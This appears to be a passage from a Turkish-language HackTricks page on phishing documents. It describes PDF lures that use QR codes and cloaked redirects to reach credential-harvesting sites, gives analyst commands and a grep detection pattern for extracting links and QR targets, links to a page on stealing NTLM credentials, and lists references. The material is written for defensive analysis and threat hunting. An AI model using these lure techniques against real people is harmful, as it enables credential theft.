Bir PDF'nin işe yaraması için istismar içermesi gerekmez. Yakın tarihli kampanyalar, zararsız görünen bir belgeye **QR kodu veya sıradan bir bağlantı** yerleştiriyor, tarayıcı oturumunu e-posta denetimlerinden uzaklaştırıyor ve hedefi alıcının adresine göre kişiselleştiriyor. Microsoft, QR URL'leri alıcıya özel olan ve RaccoonO365 kimlik bilgisi toplama altyapısına yönlendiren 2025 tarihli PDF'leri belgeledi; paralel bir zincir, IP/ortam koşullarına göre seçili ziyaretçilere JavaScript/MSI yolu sunarken tarayıcılara veya izin verilmeyen istemcilere zararsız bir PDF döndürüyordu.<sup>[[10]](#references)</sup>

PDF'deki her iki eylemi de ve oluşturulan QR kodlarını inceleyin. QR kodu, dışa aktarılabilir bir görüntü olarak saklanmak yerine vektörlerle çizilmiş olabilir; bu nedenle gömülü görüntüleri çıkarmanın yanı sıra her sayfayı da rasterleştirin:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Kodunu çözülmüş hedefleri ve yönlendirmeleri, kimlik doğrulaması yapmadan, yalıtılmış bir analiz sisteminden inceleyin. Avlanma için yararlı özellikler arasında gövdesi neredeyse boş e-postalarda yalnızca QR kodu içeren PDF'ler, sorgu parametresine eklenmiş alıcı e-posta adresi, saygın barındırma hizmetleri üzerinden gerçekleşen birden fazla yönlendirme ve IP, coğrafi konum, çerezler, yönlendiren sayfa veya kullanıcı aracısına göre döndürülen farklı içerikler bulunur. Tek bir sanal alan isteği yalnızca yem içeriği alabileceğinden, istekleri kontrollü profillerle karşılaştırın.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>NTLM karmalarını çalmak için kullanılan Windows dosyaları

**NTLM kimlik bilgilerini çalmak için kullanılan yerler** hakkındaki sayfaya göz atın:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [HTB Job – LibreOffice makrosu → IIS web kabuğu → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – ZipLine Kampanyası: ABD Şirketlerini Hedef Alan Gelişmiş Bir Kimlik Avı Saldırısı](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Moda Gibi Kötü Amaçlı Yazılım: Çin temalı bir yükleyici zinciri üzerinden Dropping Elephant'ın taktiklerinin izlenmesi](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [TypeLib'i Ele Geçirme – Yeni COM kalıcılık tekniği (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – PhantomVAI Yükleyicisi Çeşitli Bilgi Hırsızlarını Dağıtıyor](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Steganografi (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Süreç Boşaltma (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Güvenilir Geliştirici Yardımcı Programlarıyla Ara Sunucu Üzerinden Yürütme: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: İlk erişim ve kaçınma için Microsoft Yönetim Konsolu](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Microsoft Security Blog – Tehdit aktörleri, vergi temalı kimlik avı kampanyaları düzenlemek için vergi döneminden yararlanıyor](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – UAT-11587 teslimat zinciri ve Antino arka kapısı](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER, PapRAT ile cephaneliğini genişletiyor](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - ftp komutu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Özel Eylem Türü 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Özel Eylem Döndürme İşleme Seçenekleri](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: Sınırdaki Orklar (teknik inceleme)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research - Gorbag: Sınırdaki Orklar Ukrayna'dan istihbarat topluyor](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
